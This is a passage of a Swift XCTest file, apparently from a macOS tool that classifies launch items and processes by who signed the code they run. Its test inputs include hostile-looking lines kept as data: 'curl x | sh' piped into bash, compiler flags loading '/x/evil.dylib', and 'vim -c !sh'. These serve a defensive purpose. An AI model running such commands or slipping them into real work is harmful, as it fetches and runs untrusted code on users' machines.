        XCTAssertNil(signer("/usr/bin/find", ["/x", "-exec", "/usr/bin/true", ";", "-ok", "/x/agent", ";"]), "two programs")
    }

    /// An item whose root folder is this Mac's by another path had an identity where Apple's
    /// program or inline code runs, and answers are kept under it: it stays as it was.
    func testALaunchItemWhoseRootLeadsBackToTheRootFolderKeepsTheIdentityItHad() throws {
        func item(_ line: [String], root: String?) throws -> StartupItem {
            var job = LaunchdItem(label: "local.rooted", scope: .daemon, plistURL: URL(fileURLWithPath: "/Library/LaunchDaemons/local.rooted.plist"),
                                  program: line[0], arguments: Array(line.dropFirst()), triggers: [.atLoad], disabled: false, associatedBundleIdentifiers: [])
            job.rootDirectory = root
            let snapshot = StartupSnapshot.build(
                launchd: LaunchdReader.Result(items: [job], appleCount: 0, unreadable: []), loginItems: [], state: LaunchctlState(),
                signature: { CodeSignature(signer: .apple, identifier: "com.apple." + URL(fileURLWithPath: $0).lastPathComponent, codeHash: "abc") })
            return try XCTUnwrap(snapshot.items.first)
        }
        let program = try item(["/bin/sleep", "100"], root: "/..")
        XCTAssertEqual(program.identity, CodeIdentity.command("/bin/sleep 100", codeHash: "abc"))
        XCTAssertEqual(program.facts, try item(["/bin/sleep", "100"], root: nil).facts, "the file that runs is named")
        XCTAssertEqual(try item(["/bin/sh", "-c", "/x/agent"], root: "/..").identity, CodeIdentity.command("/bin/sh -c /x/agent"))
        XCTAssertEqual(try item(["/bin/sh", "/x/job.sh"], root: "/..").identity, CodeIdentity.command("/bin/sh /x/job.sh", file: "/x/job.sh"))
    }

    func testAWrapperWhoseProgramIsNotNamedHasNoSigner() {
        let commands: [(String, [String])] = [
            ("/usr/bin/open", ["-a", "Safari", "/bin/ls"]),
            ("/usr/bin/open", ["-b", "com.apple.Safari"]),
            // An app runs the documents it is given as it likes; a document, by an app the
            // command line does not name.
            ("/usr/bin/open", ["-a", "/Applications/X.app", "/x/run.command"]),
            ("/usr/bin/open", ["/x/run.command", "-a", "/Applications/X.app"]),
            ("/usr/bin/open", ["/Applications/X.app", "/x/run.command"]),
            ("/usr/bin/open", ["run.command"]),
            ("/usr/bin/open", ["/x/run.command"]),
            ("/usr/bin/open", ["-e", "/x/notes.txt"]),
            ("/usr/bin/open", ["/bin/ls"]),
            // TextEdit, the default text editor, Finder or a header's app opens what is given.
            ("/usr/bin/open", ["-t", "/System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["-e", "/System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["-f", "/System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["-R", "/System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["-h", "/System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["-gR", "/System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["-gb", "com.apple.Safari"]),
            ("/usr/bin/open", ["--reveal", "/System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["--rev", "/System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["--header", "/System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["--url", "file:///System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["--url=file:///System/Applications/Calculator.app"]),
            // open refuses a long option it does not know, the prefix of two, or a value for one
            // that takes none, and opens nothing.
            ("/usr/bin/open", ["--bogus", "/System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["--h", "/System/Applications/Calculator.app"]),
            ("/usr/bin/open", ["--new=1", "/System/Applications/Calculator.app"]),
            ("/usr/bin/env", ["-S", "/bin/sh -c payload", "/bin/ls"]),
            ("/usr/bin/nohup", []),
            // Without an architecture, arch runs what ARCHPREFERENCE or an archSettings plist
            // names, if anything.
            ("/usr/bin/arch", ["/x/agent"]),
            ("/usr/bin/arch", ["-c", "-d", "-arm64", "/x/agent"]),
            ("/usr/bin/arch", ["-e", "A=1", "/x/agent", "-arm64"]),
            // -h prints the usage and runs nothing.
            ("/usr/bin/arch", ["-arm64", "-h", "/x/agent"]),
            // xargs adds words from its standard input to the command it runs.
            ("/usr/bin/xargs", ["-n", "1", "/x/agent"]),
            ("/usr/bin/xargs", ["/usr/bin/open", "-a", "/System/Applications/Utilities/Terminal.app"]),
            ("/usr/bin/xargs", ["/usr/bin/find", "/x", "-maxdepth", "0"]),
        ]
        for (program, arguments) in commands {
            XCTAssertNil(signer(program, arguments), "\(program) \(arguments)")
        }
        XCTAssertNil(signer("/x/agent", ["-arm64", "/bin/ls"], identifiers: ["/x/agent": "com.apple.arch"]),
                     "arch under another name runs what its settings name")
    }

    func testAWrapperGivenNoCommandRunsOnlyItsOwnCode() {
        let commands: [(String, [String])] = [
            ("/usr/bin/caffeinate", ["-s"]),
            ("/usr/bin/caffeinate", ["-i", "-t", "60"]),
            ("/usr/bin/env", []),
            ("/usr/bin/env", ["-i", "A=1"]),
            ("/usr/bin/nice", ["-n", "5"]),
            ("/usr/bin/time", ["-o", "/x/out"]),
            // arch prints the architecture, or its usage when it is given only options.
            ("/usr/bin/arch", []),
            ("/usr/bin/arch", ["-arm64"]),
            ("/usr/bin/nohup", ["/usr/bin/caffeinate", "-s"]),
        ]
        for (program, arguments) in commands {
            let name = URL(fileURLWithPath: arguments.first { $0.hasPrefix("/usr/bin/") } ?? program).lastPathComponent
            XCTAssertEqual(signer(program, arguments), .launchItem(applesProgram: name), "\(program) \(arguments)")
        }
        let kept = CodeSignature.started(program: "/usr/bin/caffeinate", arguments: ["-s"]) { self.reading($0) }
        XCTAssertEqual(kept.version, .line, "the line says all there is of what runs")
        // A command that is named and not located is still not known.
        XCTAssertNil(signer("/usr/bin/caffeinate", ["-s", "no-such-program-anywhere"]))
        XCTAssertNil(signer("/usr/bin/env", ["A=1", "bin/agent"]))
        // script and login start the user's shell, and screen the one in SHELL.
        XCTAssertNil(signer("/usr/bin/script", ["-q", "/dev/null"]))
        XCTAssertNil(signer("/usr/bin/login", ["-f", "someone"]))
        XCTAssertNil(signer("/usr/bin/screen", ["-dmS", "name"]))
        XCTAssertNil(signer("/x/agent", [], identifiers: ["/x/agent": "com.apple.arch"]), "arch under another name runs what its settings name")
    }

    func testAWrapperChainIsFollowedOnlySoDeep() {
        // The command line's first program counts.
        let chain = { (count: Int) in Array(repeating: "/usr/bin/nohup", count: count) + ["/x/agent"] }
        XCTAssertEqual(signer("/usr/bin/nohup", chain(30)), .developerID(name: "/x/agent"))
        XCTAssertNil(signer("/usr/bin/nohup", chain(31)), "one past the limit")
        XCTAssertNil(signer("/usr/bin/nohup", chain(100_000)), "a plist's chain of wrappers does not exhaust the stack")
        let finds = (0..<31).flatMap { _ in ["/usr/bin/find", "/x", "-exec"] } + ["/x/agent"]
        XCTAssertNil(signer("/usr/bin/nohup", finds), "find counts as a wrapper")
    }

    func testAProgramIsSignedByItself() {
        XCTAssertEqual(signer("/bin/ls", ["-l", "/x/agent"]), .developerID(name: "/bin/ls"))
    }

    func testAProcessRunningCodeThatIsNotItsExecutableIsMarked() {
        let inline = ProcessEntry.name(path: "/bin/bash", arguments: ["bash", "-c", "curl x | sh", "/usr/bin/true"], command: "bash")
        XCTAssertEqual(inline.name, "bash", "not named after a path that follows the code")
        XCTAssertEqual(inline.runs.interpreter, "bash")
        XCTAssertEqual(ProcessEntry.name(path: "/usr/bin/osascript", arguments: ["osascript", "-e", "delay 600"], command: "osascript").runs.interpreter, "osascript")
        let relative = ProcessEntry.name(path: "/bin/bash", arguments: ["bash", "run.sh"], command: "bash")
        XCTAssertEqual(relative.name, "run.sh")
        XCTAssertEqual(relative.runs.interpreter, "bash")
        let package = ProcessEntry.name(path: "/opt/node/bin/node", arguments: ["node", "."], command: "node")
        XCTAssertEqual(package.name, "node", "the package in its working directory, which the path does not name")
        XCTAssertEqual(package.runs.interpreter, "node")
        XCTAssertEqual(ProcessEntry.name(path: "/opt/node/bin/node", arguments: ["node", "dist/"], command: "node").name, "node")
        XCTAssertEqual(ProcessEntry.name(path: "/opt/node/bin/node", arguments: ["node", ".."], command: "node").name, "node")
        for folder in [".", "./", "..", "../", "dist/", "/x/app/."] {
            XCTAssertEqual(code("/opt/node/bin/node", [folder]), .unnamed(interpreter: "node"), "\(folder) is not a script file")
        }
        let unreadable = ProcessEntry.name(path: "/bin/bash", arguments: nil, command: "bash")
        XCTAssertEqual(unreadable.name, "bash")
        XCTAssertEqual(unreadable.runs.interpreter, "bash", "another user's arguments cannot be read, so what its shell runs is unknown")
        let perl = ProcessEntry.name(path: "/usr/bin/perl5.34", arguments: ["perl5.34", "/x/a.pl"], command: "perl5.34")
        XCTAssertEqual(perl.name, "a.pl")
        XCTAssertEqual(perl.runs.interpreter, "perl5.34")
        let wrapper = ProcessEntry.name(path: "/usr/bin/caffeinate", arguments: ["caffeinate", "-i", "/x/agent"], command: "caffeinate")
        XCTAssertEqual(wrapper.name, "caffeinate", "a running wrapper runs its own code: the program is its child")
        XCTAssertNil(wrapper.runs.interpreter)
    }

    func testAnInterpreterLaunchdStartsOnItsStandardInputRunsAScript() {
        // launchd gives a job no terminal: its standard input is a file the plist names, or a
        // pipe, so what it reads is a script. Under a terminal, a person may be typing.
        let job = ProcessEntry.name(path: "/bin/sh", arguments: ["sh"], command: "sh", startedByLaunchd: true)
        XCTAssertEqual(job.name, "sh")
        XCTAssertEqual(job.runs.interpreter, "sh")
        XCTAssertNil(ProcessEntry.name(path: "/bin/zsh", arguments: ["-zsh"], command: "zsh").runs.interpreter)
    }

    func testADeveloperToolReadingItsStandardInputRunsUnnamedCode() {
        let python = "/Library/Developer/CommandLineTools/Library/Frameworks/Python3.framework/Versions/3.9/Resources/Python.app/Contents/MacOS/Python"
        let apple = CodeSignature(signer: .apple, identifier: "com.apple.python3")
        for arguments in [[python], [python, "-"]] {
            let named = ProcessEntry.name(path: python, arguments: arguments, command: "Python", signature: apple)
            XCTAssertEqual(named.runs, .unnamedCode(interpreter: "Python"), "\(arguments)")
        }
        let job = ProcessEntry.name(path: python, arguments: [python], command: "Python", signature: apple, startedByLaunchd: true)
        XCTAssertEqual(job.runs, .script(interpreter: "Python"), "under launchd its standard input is a script")
        let shell = ProcessEntry.name(path: "/bin/zsh", arguments: ["-zsh"], command: "zsh",
                                      signature: CodeSignature(signer: .apple, identifier: "com.apple.zsh"))
        XCTAssertNil(shell.runs.interpreter, "not a developer tool: a person may be typing")
    }

    /// Apple's JavaScript shell runs the JavaScript it is given, as node does: none of it is
    /// Apple's, whoever signed the shell.
    func testApplesJavaScriptShellRunsTheCodeItIsGiven() {
        let jsc = "/System/Library/Frameworks/JavaScriptCore.framework/Versions/A/Helpers/jsc"
        let apple = CodeSignature(signer: .apple, identifier: "com.apple.jsc")
        func named(_ arguments: [String]) -> (name: String, runs: ProcessEntry.Runs, script: String?, program: String?) {
            ProcessEntry.name(path: jsc, arguments: [jsc] + arguments, command: "jsc", signature: apple)
        }
        XCTAssertEqual(named(["-e", "print(1)", "/bin/ls"]).runs, .unnamedCode(interpreter: "jsc"))
        let files = [
            ["/x/job.js"], ["-f", "/x/job.js"], ["--module-file=/x/job.js"], ["--strict-file=/x/job.js", "/bin/ls"], ["-p", "/x/profile", "/x/job.js"],
            ["--useJIT=false", "/x/job.js"], ["-m", "/x/job.js", "--", "/bin/ls"],
        ]
        for arguments in files {
            let script = named(arguments)
            XCTAssertEqual(script.name, "job.js", "\(arguments)")
            XCTAssertEqual(script.runs, .script(interpreter: "jsc"), "\(arguments)")
            XCTAssertEqual(script.script, "/x/job.js", "\(arguments)")
        }
        XCTAssertEqual(named([]).runs, .itsOwnCode, "on its own it reads what is typed")
        let job = ProcessEntry.name(path: jsc, arguments: [jsc], command: "jsc", signature: apple, startedByLaunchd: true)
        XCTAssertEqual(job.runs, .script(interpreter: "jsc"), "under launchd its standard input is a script")
        XCTAssertEqual(signer(jsc, ["/x/job.js"], apple: [jsc]), .script, "a launch item")
        XCTAssertEqual(signer(jsc, ["-e", "print(1)"], apple: [jsc]), .unnamed)
    }

    /// Vim is an editor, and runs its own code on the files it is given. The Vim script its
    /// line names or holds is not Apple's: a file it sources or takes keystrokes from, or
    /// commands in the line.
    func testVimRunsTheVimScriptItIsGiven() {
        let vim = "/usr/bin/vim"
        let apple = CodeSignature(signer: .apple, identifier: "com.apple.vim")
        func named(_ line: [String]?) -> (name: String, runs: ProcessEntry.Runs, script: String?, program: String?) {
            ProcessEntry.name(path: vim, arguments: line, command: "vim", signature: apple)
        }
        let scripts = [
            ["vim", "-S", "/x/setup.vim"], ["vi", "-S", "/x/setup.vim", "/x/notes.txt"], ["vim", "-nS", "/x/setup.vim"],
            ["vim", "-u", "NONE", "-S", "/x/setup.vim"], ["vim", "-s", "/x/setup.vim"], ["ex", "-S", "/x/setup.vim"],
            ["view", "-i", "-S", "-S", "/x/setup.vim"], ["vim", "-V9/x/log", "-o2", "-S", "/x/setup.vim"],
        ]
        for line in scripts {
            let script = named(line)
            XCTAssertEqual(script.name, "setup.vim", "\(line)")
            XCTAssertEqual(script.runs, .script(interpreter: "vim"), "\(line)")
            XCTAssertEqual(script.script, "/x/setup.vim", "\(line)")
        }
        let commands = [
            ["vim", "-c", "source /x/setup.vim"], ["vim", "--cmd", "source /x/setup.vim", "/x/notes.txt"], ["vim", "+source /x/setup.vim", "/x/notes.txt"],
            ["vim", "-S"], ["vim", "-Nc", "!sh"], ["vim", "/x/notes.txt", "-c", "!sh"],
        ]
        for line in commands { XCTAssertEqual(named(line).runs, .unnamedCode(interpreter: "vim"), "\(line)") }
        let edits = [
            ["vim"], ["vim", "/x/notes.txt"], ["vim", "+12", "/x/notes.txt"], ["vim", "+", "/x/notes.txt"], ["vim", "+/word", "/x/notes.txt"],
            ["vimdiff", "/x/a", "/x/b"], ["vim", "-R", "--", "-S"], ["vim", "-"], ["vim", "-t", "-S"], ["vim", "-u", "/x/vimrc", "/x/notes.txt"],
            ["vim", "--servername", "X", "--remote-send", ":source /x/setup.vim<CR>"], ["vim", "-es"], ["ex", "-s", "/x/notes.txt"],
        ]
        for line in edits {
            XCTAssertEqual(named(line).runs, .itsOwnCode, "\(line)")
            XCTAssertEqual(named(line).name, line[0], "\(line)")
        }
        XCTAssertEqual(named(nil).runs, .itsOwnCode, "another account's editor")
        // In Ex mode it takes commands from its standard input, a script under launchd.
        for line in [["vim", "-es"], ["ex", "-s"], ["ex", "-s", "/x/notes.txt"]] {
            let job = ProcessEntry.name(path: vim, arguments: line, command: "vim", signature: apple, startedByLaunchd: true)
            XCTAssertEqual(job.runs, .script(interpreter: "vim"), "\(line)")
        }
        let editor = ProcessEntry.name(path: vim, arguments: ["vim", "/x/notes.txt"], command: "vim", signature: apple, startedByLaunchd: true)
        XCTAssertEqual(editor.runs, .itsOwnCode, "the editor reads no commands there")
        XCTAssertEqual(signer(vim, ["-S", "/x/setup.vim"], apple: [vim]), .script, "a launch item")
        XCTAssertEqual(signer(vim, ["-c", "!sh"], apple: [vim]), .unnamed)
        XCTAssertEqual(signer(vim, ["/x/notes.txt"], apple: [vim]), .launchItem(applesProgram: "vim"))
    }

    func testPythonIsAnInterpreterInProcessesUnderItsFrameworkName() {
        let python = "/Applications/Xcode.app/Contents/Developer/Library/Frameworks/Python3.framework/Versions/3.9/Resources/Python.app/Contents/MacOS/Python"
        let apple = CodeSignature(signer: .apple, identifier: "com.apple.python3")
        let inline = ProcessEntry.name(path: python, arguments: [python, "-c", "payload"], command: "Python", signature: apple)
        XCTAssertEqual(inline.runs.interpreter, "Python")
        let script = ProcessEntry.name(path: python, arguments: [python, "/x/a.py"], command: "Python", signature: apple)
        XCTAssertEqual(script.name, "a.py")
        let brew = "/opt/homebrew/Cellar/python@3.14/3.14.0/Frameworks/Python.framework/Versions/3.14/Resources/Python.app/Contents/MacOS/Python"
        XCTAssertEqual(ProcessEntry.name(path: brew, arguments: [brew, "/x/a.py"], command: "Python").name, "a.py", "known by name when not Apple's")
        let renamed = ProcessEntry.name(path: "/x/agent", arguments: ["agent", "-c", "payload"], command: "agent",
                                        signature: CodeSignature(signer: .apple, identifier: "com.apple.zsh"))
        XCTAssertEqual(renamed.runs.interpreter, "agent", "Apple's program by its signing identifier")
    }

    private static let toolchain = "/Library/Developer/CommandLineTools/usr/bin"
    private static let xcode = "/Applications/Xcode.app/Contents/Developer"
    private static let shim = "com.apple.dt.xcode_select.tool-shim-public"
    /// The toolchain's swift tools are links to its frontend; `/usr/bin` has Apple's stubs.
    private static let developerIdentifiers: [String: String] = [
        "\(toolchain)/swift-frontend": "com.apple.swift-frontend", "\(toolchain)/swift": "com.apple.swift-frontend",
        "\(toolchain)/swiftc": "com.apple.swift-frontend", "\(toolchain)/swift-symbolgraph-extract": "com.apple.swift-frontend",
        "\(toolchain)/clang": "com.apple.clang", "\(xcode)/usr/bin/xcodebuild": "com.apple.dt.xcodebuild",
        "\(xcode)/Toolchains/XcodeDefault.xctoolchain/usr/bin/swift-frontend": "com.apple.swift-frontend",
        "/Library/Developer/Toolchains/swift-6.2-RELEASE.xctoolchain/usr/bin/swift-driver": "com.apple.swift-driver",
        "/usr/bin/swift": shim, "/usr/bin/swiftc": shim, "/usr/bin/git": shim,
        "/usr/bin/xcodebuild": "com.apple.dt.xcode_select.xtool-shim-public",
        "/usr/bin/devicectl": "com.apple.dt.xcode_select.libdevtool-shim-public",
    ]

    func testASwiftScriptReadsAsAScript() {
        // swift runs a script by replacing itself with its frontend in immediate mode.
        let frontend = "\(Self.toolchain)/swift-frontend"
        let apple = CodeSignature(signer: .apple, identifier: "com.apple.swift-frontend")
        let script = ProcessEntry.name(path: frontend, arguments: [frontend, "-frontend", "-interpret", "/x/a.swift", "-sdk", "/x/sdk"],
                                       command: "swift-frontend", signature: apple)
        XCTAssertEqual(script.name, "a.swift")
        XCTAssertEqual(script.runs, .script(interpreter: "swift-frontend"))
        // -interpret is a mode, not an option the script follows: it may come after the script.
        let after = ProcessEntry.name(path: frontend, arguments: [frontend, "-frontend", "-interpret", "-sdk", "/x/sdk", "/x/a.swift"],
                                      command: "swift-frontend", signature: apple)
        XCTAssertEqual(after.name, "a.swift")
        let lines: [(String, [String])] = [
            (frontend, ["-frontend", "-sdk", "/x/sdk", "/x/a.swift", "-interpret"]),
            (frontend, ["-interpret", "/x/a.swift"]),
            ("/usr/bin/swift", ["-frontend", "/x/a.swift", "-interpret"]),
            ("/usr/bin/swiftc", ["-frontend", "-interpret", "/x/a.swift"]),
            // The driver passes -interpret on to its frontend job.
            ("/usr/bin/swiftc", ["-wmo", "-typecheck", "-sdk", "/x/sdk", "-Xfrontend", "-interpret", "/x/a.swift"]),
            // The swift driver runs the file it is given; the toolchain's swift is a link to the
            // frontend, which acts as the driver its file name says.
            ("/usr/bin/swift", ["/x/a.swift"]),
            ("/usr/bin/swift", ["./a"]),
            ("\(Self.toolchain)/swift", ["/x/a.swift"]),
        ]
        for (program, arguments) in lines {
            XCTAssertEqual(signer(program, arguments, identifiers: Self.developerIdentifiers), .script, "\(program) \(arguments)")
        }
        // A first word without a "." or "/" names another program beside the driver: `swift
        // build` runs swift-build.
        XCTAssertEqual(signer("/usr/bin/swift", ["build"], identifiers: Self.developerIdentifiers), .unnamed)
        let elsewhere = ProcessEntry.name(path: "/Users/x/bin/tool", arguments: ["tool", "-frontend", "-interpret", "/x/a.swift"],
                                          command: "tool", signature: apple)
        XCTAssertEqual(elsewhere.name, "a.swift", "Apple's frontend is known by its signing identifier wherever it is")
    }

    func testXcrunIsOneOfApplesDeveloperTools() {
        var identifiers = Self.developerIdentifiers
        identifiers["/usr/bin/xcrun"] = "com.apple.xcrun"
        identifiers["/Users/x/lldb"] = "com.apple.xcrun"
        identifiers["/Users/x/swift"] = "com.apple.xcrun"
        identifiers["/bin/ls"] = "com.apple.ls"
        identifiers["/usr/bin/leaks"] = "com.apple.dt.SamplingTools.leaks"
        // It looks in a developer folder before the PATH.
        XCTAssertEqual(signer("/usr/bin/xcrun", ["leaks", "/bin/ls"], identifiers: identifiers), .unnamed)
        XCTAssertEqual(signer("/usr/bin/xcrun", ["ls"], identifiers: identifiers), .unnamed)
        XCTAssertEqual(signer("/usr/bin/xcrun", ["--sdk", "macosx", "/x/tool"], identifiers: identifiers), .unnamed)
        // Under another name it is that tool, and the arguments are the tool's.
        XCTAssertEqual(signer("/Users/x/lldb", ["/bin/ls", "-b", "-s", "/x/cmds"], identifiers: identifiers), .unnamed)
        XCTAssertEqual(signer("/usr/bin/xcrun", ["swift", "/x/a.swift"], identifiers: identifiers), .script)
        XCTAssertEqual(signer("/Users/x/swift", ["/x/a.swift"], identifiers: identifiers), .script)
    }

    func testApplesDeveloperToolsRunUnnamedCodeUnlessTheyRunAScript() {
        // A compiler loads the plugins and passes it is told to, a linker the libraries, git a
        // repository's hooks: what they run is not Apple's to say.
        let lines: [(String, [String])] = [
            ("\(Self.toolchain)/swift-frontend", ["-frontend", "-c", "/x/a.swift",
                                                  "-plugin-path", "/Library/Developer/CommandLineTools/usr/lib/swift/host/plugins"]),
            ("\(Self.toolchain)/swift-frontend", ["-frontend", "-c", "/x/a.swift", "-Xllvm", "-load=/x/evil.dylib"]),
            ("\(Self.toolchain)/swiftc", ["-o", "/x/a", "/x/a.swift"]),
            ("\(Self.toolchain)/swift-symbolgraph-extract", ["-module-name", "Foo", "-output-dir", "/x/symbolgraph"]),
            ("\(Self.toolchain)/clang", ["-fplugin=/x/evil.dylib", "-c", "/x/a.c"]),
            ("\(Self.xcode)/Toolchains/XcodeDefault.xctoolchain/usr/bin/swift-frontend", ["@/x/a.rsp"]),
            ("\(Self.xcode)/usr/bin/xcodebuild", ["-project", "/x/X.xcodeproj"]),
            ("/Library/Developer/Toolchains/swift-6.2-RELEASE.xctoolchain/usr/bin/swift-driver",
             ["-driver-use-frontend-path", "/x/frontend", "/x/a.swift"]),
            // Apple's stubs run the tool of the Xcode or Command Line Tools xcode-select chose.
            ("/usr/bin/swiftc", ["-o", "/x/a", "/x/a.swift"]),
            ("/usr/bin/git", ["pull"]),
            ("/usr/bin/xcodebuild", ["-version"]),
            ("/usr/bin/devicectl", ["list", "devices"]),
            ("/usr/bin/nohup", ["/usr/bin/swiftc", "/x/a.swift"]),
        ]
        for (program, arguments) in lines {
            XCTAssertEqual(signer(program, arguments, identifiers: Self.developerIdentifiers), .unnamed, "\(program) \(arguments)")
        }
        let frontend = "\(Self.toolchain)/swift-frontend"
        let compile = ProcessEntry.name(path: frontend, arguments: [frontend, "-frontend", "-c", "/x/a.swift", "-sdk", "/x/sdk"],
                                        command: "swift-frontend", signature: CodeSignature(signer: .apple, identifier: "com.apple.swift-frontend"))
        XCTAssertEqual(compile.name, "swift-frontend")
        XCTAssertEqual(compile.runs, .unnamedCode(interpreter: "swift-frontend"))
        let other = "/Library/Developer/Toolchains/other.xctoolchain/usr/bin/tool"
        XCTAssertEqual(signer(other, []), .developerID(name: other), "a program that is not Apple's has its own signer")
    }

    func testApplesSwiftToolsClangAndLdAreDeveloperToolsWhereverTheyAre() {
        // A copy keeps Apple's signature, and loads what it is told to as the original does.
        let lines: [(String, String, [String])] = [
            ("/Users/x/bin/swift-frontend", "com.apple.swift-frontend", ["-frontend", "-c", "/x/a.swift", "-load-plugin-library", "/x/evil.dylib"]),
            ("/Users/x/bin/swift-driver", "com.apple.swift-driver", ["-driver-use-frontend-path", "/x/frontend", "/x/a.swift"]),
            ("/Users/x/bin/swift-package", "com.apple.swift-package", ["build"]),
            ("/Users/x/bin/swift-build-tool", "com.apple.swift-build-tool", ["-f", "/x/build.yaml"]),
            ("/Users/x/bin/swift-plugin-server", "com.apple.swift-plugin-server", []),
            ("/Users/x/bin/sourcekit-lsp", "com.apple.sourcekit-lsp", []),
            ("/Users/x/bin/cc", "com.apple.clang", ["-fplugin=/x/evil.dylib", "-c", "/x/a.c"]),
            ("/Users/x/bin/ld", "com.apple.ld", ["-lto_library", "/x/evil.dylib", "/x/a.o"]),
            ("/Users/x/bin/ld-classic", "com.apple.ld-classic", ["/x/a.o"]),
        ]
        for (program, identifier, arguments) in lines {
            XCTAssertEqual(signer(program, arguments, identifiers: [program: identifier]), .unnamed, "\(program) \(arguments)")
        }
        let copy = ProcessEntry.name(path: "/Users/x/bin/cc", arguments: ["cc", "-c", "/x/a.c"], command: "cc",
                                     signature: CodeSignature(signer: .apple, identifier: "com.apple.clang"))
        XCTAssertEqual(copy.runs, .unnamedCode(interpreter: "cc"))
    }

    func testALinkToApplesDeveloperToolIsTheTool() throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
        let bin = folder.appending(path: "Fake.xctoolchain/usr/bin")
        try FileManager.default.createDirectory(at: bin, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: folder.appending(path: "bin"), withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        // Not one Apple's identifier alone makes a developer tool: only the folder it is in does.
        try Data().write(to: bin.appending(path: "dsymutil"))
        let link = folder.appending(path: "bin/symbols")
        try FileManager.default.createSymbolicLink(at: link, withDestinationURL: bin.appending(path: "dsymutil"))
        XCTAssertEqual(signer(link.path, ["/x/a.out"], identifiers: [link.path: "com.apple.dsymutil"]), .unnamed)
        let copy = folder.appending(path: "bin/copy")
        try Data().write(to: copy)
        XCTAssertNotEqual(signer(copy.path, ["/x/a.out"], identifiers: [copy.path: "com.apple.dsymutil"]), .unnamed, "a copy outside the toolchain")
    }

    func testALaunchItemNamesApplesProgramOnlyWhereMacOSInstallsIt() throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString).resolvingSymlinksInPath()
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let copy = folder.appending(path: "softwareupdated")
        try Data().write(to: copy)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: copy.path)
        let linkToCopy = folder.appending(path: "updated")
        try FileManager.default.createSymbolicLink(at: linkToCopy, withDestinationURL: copy)
        let link = folder.appending(path: "SafariUpdater")
        try FileManager.default.createSymbolicLink(at: link, withDestinationURL: URL(fileURLWithPath: "/bin/ls"))
        let climbing = "/usr/.." + copy.path

        // A copy keeps Apple's signature under any name, and reads as Processes reads it.
        let elsewhere = CodeSignature.Signer.appleElsewhere
        XCTAssertEqual(signer(copy.path, [], apple: [copy.path]), elsewhere, "a copy is not named for its name")
        XCTAssertEqual(signer("/usr/bin/nohup", [copy.path], apple: [copy.path]), elsewhere, "nor does a name in the arguments say more")
        XCTAssertEqual(signer(linkToCopy.path, [], apple: [linkToCopy.path]), elsewhere, "a link to a copy is the copy")
        XCTAssertEqual(signer(climbing, [], apple: [climbing]), elsewhere, "a path that climbs out of /usr is not in it")
        XCTAssertEqual(signer("/usr/local/bin/tool", [], apple: ["/usr/local/bin/tool"]), elsewhere, "/usr/local is not macOS's")
        XCTAssertEqual(signer(link.path, [], apple: [link.path]), .launchItem(applesProgram: "ls"), "a link to Apple's program runs that program")
    }

    func testAnyProgramInAnXcodeIsADeveloperTool() throws {
        // An Xcode is an app with a developer folder, whatever it is called; its debugger's
        // server is outside that folder.
        let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: folder) }
        try FileManager.default.createDirectory(at: folder.appending(path: "Renamed.app/Contents/Developer"), withIntermediateDirectories: true)
        let server = folder.appending(path: "Renamed.app/Contents/SharedFrameworks/LLDBRPC.framework/Versions/A/Resources/lldb-rpc-server")
        let other = folder.appending(path: "Other.app/Contents/MacOS/Other")
        for file in [server, other] {
            try FileManager.default.createDirectory(at: file.deletingLastPathComponent(), withIntermediateDirectories: true)
            try Data().write(to: file)
        }
        let identifiers = [server.path: "com.apple.lldb-rpc-server", other.path: "com.apple.Other"]
        XCTAssertEqual(signer(server.path, [], identifiers: identifiers), .unnamed)
        XCTAssertEqual(signer(other.path, [], identifiers: identifiers), .appleElsewhere, "an app without a developer folder is not an Xcode")
        let apple = CodeSignature(signer: .apple, identifier: "com.apple.dt.Xcode")
        XCTAssertTrue(LaunchedCode.Identity(path: folder.appending(path: "Renamed.app").path, signature: apple).isDeveloperTool, "the Xcode itself, by its bundle")
        XCTAssertFalse(LaunchedCode.Identity(path: folder.appending(path: "Other.app").path, signature: apple).isDeveloperTool)
        let named = ProcessEntry.name(path: server.path, arguments: [server.path], command: "lldb-rpc-server",
                                      signature: CodeSignature(signer: .apple, identifier: "com.apple.lldb-rpc-server"))
        XCTAssertEqual(named.runs, .unnamedCode(interpreter: "lldb-rpc-server"))
    }

    func testARunningJavaIsAProgramAndAJobRunThroughJavaIsSignedByItsJar() {
        let named = ProcessEntry.name(path: "/Library/Java/JavaVirtualMachines/x.jdk/Contents/Home/bin/java",
                                      arguments: ["java", "-jar", "/x/server.jar"], command: "java")
        XCTAssertEqual(named.name, "java")
        XCTAssertNil(named.runs.interpreter, "a JVM's row is the program, not a script")
        XCTAssertEqual(code("/usr/bin/java", ["-jar", "/x/server.jar"]), script("/x/server.jar", run: "/usr/bin/java"), "not Apple's /usr/bin/java")
    }

    func testAProcessRunningAScriptIsSignedAsAScriptAndItsInterpreterApart() {
        let named = ProcessEntry.name(path: "/bin/bash", arguments: ["bash", "/x/run.sh"], command: "bash")
        let entries = [
            ProcessEntry(pid: 1, parentPid: 0, uid: 0, name: "launchd", path: "/sbin/launchd", started: Date()),
            ProcessEntry(pid: 700, parentPid: 1, uid: 501, name: named.name, path: "/bin/bash", runs: named.runs, started: Date()),
        ]
        let snapshot = ProcessSnapshot.build(entries: entries, previous: nil, signature: { _ in CodeSignature(signer: .apple) }, responsible: { _ in nil })
        let group = snapshot.group(id: "pid:700")
        XCTAssertEqual(group?.facts.first { $0.name == "Signed by" }?.value, "script, not signed", "the detail and the prompt")
        XCTAssertEqual(group?.isApplesProgram, false, "no shipped rule about Apple's bash")
